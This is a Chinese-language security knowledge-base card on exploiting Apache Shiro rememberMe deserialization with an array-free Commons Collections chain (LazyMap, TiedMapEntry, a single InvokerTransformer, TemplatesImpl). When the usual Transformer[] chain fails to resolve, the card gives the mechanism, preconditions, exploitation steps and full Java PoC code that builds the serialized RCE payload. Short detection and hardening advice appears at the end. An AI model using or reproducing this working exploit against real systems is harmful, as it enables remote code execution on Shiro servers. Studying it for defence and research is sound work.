---
id: web-java-framework-shiro-classresolving-inputstream-no-array-cc-chain
title: Shiro rememberMe 数组类解析失败：改用无数组的 CC6+单 InvokerTransformer+TemplatesImpl 链
type: scenario
domain: web
path: web/java/framework/shiro
technique: shiro-classresolving-inputstream-no-array-cc-chain
aliases:
- Shiro Transformer[] 链失败
- ClassResolvingObjectInputStream 数组类
- Shiro 无数组 CC 链
- LazyMap 工厂直挂 InvokerTransformer
tags:
- java
- shiro
- deserialization
- rememberme
- commons-collections
- cc6
- invokertransformer
- templatesimpl
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-13'
updated: '2026-11-13'
verification:
  verified_by: verifier-V702
  verified_at: '2026-11-13T20:56:55+08:00'
  notes: 已对照原文与全部27张图核对：DefaultSerializer→ClassResolvingObjectInputStream（图04/10）、resolveClass→ClassUtils.forName(osc.getName())（图11）、ClassUtils.forName→THREAD/CLASS_CL_ACCESSOR.loadClass（图12）、'Unable to load class named [[Lorg.apache.commons.collections.Transformer;'日志（图09）、无数组链调用图与计算器弹出（图14/15）、CB依赖1.8.3（图16）均与原文/截图一致。版本边界修正（verifier-V702 下载 Maven Central shiro-core/shiro-lang 源码比对）：ClassLoader.loadClass 仅存在于 ≤1.6.0，Shiro 1.7.0 起为 SHIRO-767 的 Class.forName(fqcn,false,cl)；1.9.1–1.13.0 均已是 Class.forName，cards.json 原注 '1.13 已改为' 不准确，已修正为 1.7.0，并在卡内三处边界同步。原文未写明 sample 的 Shiro 版本（仅以 1.2.4 说明默认密钥），由 TemplatesImpl byte[][] 在原文环境可解析可推断其运行 ≥1.7.0；本地 JDK8 实测 ClassLoader.loadClass 对 [B/[[B/[L... 全部 CNFE，佐证 [[B 成功与 loadClass 不可共存。未验证点：未在本机复跑 PoC；原文未标受影响版本，affected_versions 未设置；frontmatter 无 sources/source_url。
---

## 一句话结论

Shiro 的 rememberMe 反序列化走 `ClassResolvingObjectInputStream`，其 `resolveClass` 由 Shiro 自己的 `ClassUtils.forName` 完成而非 JDK 默认的 `Class.forName`；当含 `Transformer[]` 的 CC 链在目标上报 `Unable to load class named [[Lorg.apache.commons.collections.Transformer;]` 时，可把链改写成完全不序列化数组字段的形态：`HashMap → TiedMapEntry.hashCode → LazyMap.get → 单个 InvokerTransformer("newTransformer") → TemplatesImpl`，从而在 rememberMe 入口打通字节码加载 RCE。

## 原理

- Shiro `DefaultSerializer.deserialize()` 创建的是 `org.apache.shiro.io.ClassResolvingObjectInputStream`，它重写 `resolveClass(ObjectStreamClass)`，把类名交给 `ClassUtils.forName()`（依次尝试线程上下文、Shiro 自身、系统三个 ClassLoader），而不是 JDK 默认实现里的 `Class.forName(desc.getName(), false, latestUserDefinedLoader())`。
- 这条类解析路径对数组类描述符是薄弱点：Shiro 1.2.4–1.6.0 的 `ClassUtils` 用 `ClassLoader.loadClass(fqcn)` 加载，数组名（`[L...;`、`[[B` 等）会直接 `ClassNotFoundException`；Shiro 1.7.0 起（SHIRO-767）改为 `Class.forName(fqcn, false, loader)`，原始类型数组可解析，但对象数组仍要求组件类对当时使用的 ClassLoader 可见，否则同样报错。原文未写明 sample 的 Shiro 版本（仅用 1.2.4 说明默认密钥）；由本链 `byte[][]` 在原文环境可解析可推断其运行在 ≥1.7.0 的 Class.forName 版本，此处 `[Lorg.apache.commons.collections.Transformer;` 解析失败属组件类对解析时所用 ClassLoader 不可见。
- 标准 CC1/CC3/CC6 链依赖 `ChainedTransformer`，其 `iTransformers` 字段类型为 `Transformer[]`，反序列化时必须解析 `[Lorg.apache.commons.collections.Transformer;`；`InstantiateTransformer` 的 `iParamTypes`/`iArgs` 也是数组。因此这类载荷在类解析阶段就失败，命令执行无从谈起。
- 无数组改写利用 Shiro 环境能解析 `TemplatesImpl._bytecodes`（`byte[][]`）这一点（原文实测）：`TemplatesImpl` 反序列化时 `readObject` 会把 `_tfactory` 重置为 `TransformerFactoryImpl`，`_bytecodes` 的 `byte[][]` 与 `_name` 即可满足 `newTransformer()` 的前置条件。
- 传递段不再使用 `ChainedTransformer`，而是把 `LazyMap` 的 `factory` 直接设为单个 `InvokerTransformer("newTransformer", null, null)`：`iParamTypes`/`iArgs` 为 null，序列化流中不出现数组；`TiedMapEntry` 的 key 设为 `TemplatesImpl`，`HashMap` 反序列化重建时对 key 求哈希 → `TiedMapEntry.hashCode()` → `getValue()` → `LazyMap.get(key)` → `factory.transform(templates)` → `templates.newTransformer()` → `getTransletInstance()` → `defineTransletClasses()` → `TransletClassLoader.defineClass()` 执行恶意字节码静态块。
- 构造时序：先用 `ConstantTransformer(1)` 做 `LazyMap` 工厂并完成 `put`，避免构造期就触发真实链；`put` 后 `LazyMap.remove(templates)` 清掉缓存键，再反射把 `factory` 替换为真实的 `InvokerTransformer`，最后序列化 `HashMap`。

## 触发条件

- Shiro rememberMe 反序列化入口可用（默认/已知弱密钥，或已获得可加密的有效密钥）。
- classpath 存在 Commons Collections 3.x（提供 `InvokerTransformer`/`LazyMap`/`TiedMapEntry`；原文用 3.2.1 实测）。
- 目标 JDK 可访问内部 Xalan `TemplatesImpl`（JDK 8 默认可用；高版本模块封装后需外部 Xalan 等替代 sink）。
- 目标 Shiro 的类解析行为与链匹配：1.7.0+（`Class.forName`）下 `byte[][]` 可解析；若目标为 ≤1.6.0（`ClassLoader.loadClass`），`[[B` 同样无法解析，本链不适用，需改用二次反序列化桥或 JNDI 等不含数组的 sink。
- 原文环境：Shiro sample web + 手工加密 rememberMe；CC 依赖存在但 `Transformer[]` 解析失败，改用本链后执行成功。

## 利用步骤

1. 编写继承 `com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet` 的恶意类，静态初始化块执行命令，编译后取 `.class` 字节码。
2. 反射构造 `TemplatesImpl`：`_name` 非空、`_bytecodes = new byte[][]{evilBytes}`（`_tfactory` 可由反序列化时的 `readObject` 自动补上，也可显式设为 `TransformerFactoryImpl`）。
3. 创建 `InvokerTransformer("newTransformer", null, null)`。
4. 先构造无害的 `LazyMap.decorate(new HashMap(), new ConstantTransformer(1))`，`TiedMapEntry(lazyMap, templates)` 放入外层 `HashMap`，`innerMap.remove(templates)` 清缓存。
5. 反射把 `LazyMap.factory` 替换为第 3 步的 `InvokerTransformer`，序列化外层 `HashMap`。
6. 按 Shiro rememberMe 格式 `Base64(16字节IV || AES-CBC(key, payload))` 加密，放入 Cookie（删除 JSESSIONID）发送；观察命令执行/DNS 外带。

## PoC

```java
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.keyvalue.TiedMapEntry;
import org.apache.commons.collections.map.LazyMap;

import java.io.*;
import java.lang.reflect.Field;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.util.HashMap;
import java.util.Map;

public class ShiroNoArrayCC {
    public static void main(String[] args) throws Exception {
        // 1. TemplatesImpl：_bytecodes 为继承 AbstractTranslet 的恶意类字节码
        TemplatesImpl templates = new TemplatesImpl();
        setField(templates, "_name", "aaa");
        setField(templates, "_bytecodes", new byte[][]{Files.readAllBytes(Paths.get("Demo.class"))});
        setField(templates, "_tfactory", new TransformerFactoryImpl());

        // 2. 传递段：LazyMap 工厂直挂单个 InvokerTransformer，不出现 Transformer[]
        InvokerTransformer invoker = new InvokerTransformer("newTransformer", null, null);

        Map inner = new HashMap();
        Map lazyMap = LazyMap.decorate(inner, new ConstantTransformer(1));
        TiedMapEntry entry = new TiedMapEntry(lazyMap, templates);

        HashMap outer = new HashMap();
        outer.put(entry, "bbb");     // 构造期用无害工厂，避免本地触发
        inner.remove(templates);     // 清掉 LazyMap 缓存键

        setField(lazyMap, "factory", invoker);   // 换成真实链后序列化

        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        try (ObjectOutputStream oos = new ObjectOutputStream(bos)) {
            oos.writeObject(outer);
        }
        Files.write(Paths.get("ser.bin"), bos.toByteArray());
    }

    static void setField(Object o, String name, Object v) throws Exception {
        Field f = o.getClass().getDeclaredField(name);
        f.setAccessible(true);
        f.set(o, v);
    }
}
```

```text
# 链：
# HashMap.readObject -> TiedMapEntry.hashCode -> LazyMap.get(templates)
#   -> InvokerTransformer("newTransformer").transform(templates)
#     -> TemplatesImpl.newTransformer -> defineTransletClasses -> defineClass -> <clinit>
```

## 变体与关联

- 变体：`InvokerTransformer` 的方法名可换成 `getOutputProperties`（与 CC11 形态等价，最终同样进入 `newTransformer()`）。
- 变体：触发段可换 `HashSet`/`BadAttributeValueExpException` 等，只要整条链不引入数组字段即可。
- 关联：[[web-java-framework-shiro-550-manual-rememberme-payload]]（rememberMe 加密格式与数组链限制的基线）、[[web-java-deserialization-cc11-lazymap-tiedmapentry-templatesimpl-no-chainedtransformer]]（同构的无 `ChainedTransformer` 链，触发原因是黑名单）、[[web-java-deser-resolveclass-urlclassloader-array-class-secondary-bypass]]（数组类解析限制的二次反序列化绕过）、[[web-java-deser-commonscollections-cc6-cc3-templatesimpl]]（带数组的 CC6+CC3 组合链对照）。
- 边界：Shiro ≤1.6.0 的 `ClassUtils` 用 `ClassLoader.loadClass`，连 `[[B` 都不能解析，本链不适用；1.7.0 起（SHIRO-767）才改为 `Class.forName`；类加载器可见性（如 CC 依赖的 scope/部署位置）也会影响对象数组的解析结果。

## 检测与防御

- 检测：rememberMe 异常长 Cookie；反序列化异常栈出现 `Unable to load class named [[L`/`Unable to load ObjectStreamClass`；流中出现 `LazyMap`+`TiedMapEntry`+`InvokerTransformer`+`TemplatesImpl` 组合。
- 防御：升级 Shiro 并配置强随机密钥；移除不必要的 Commons Collections 依赖或升级 3.2.2+；JEP 290 `ObjectInputFilter` 白名单拒绝 `TiedMapEntry`/`LazyMap`/`TemplatesImpl`；不要依赖自定义 `ClassUtils` 作为安全边界。
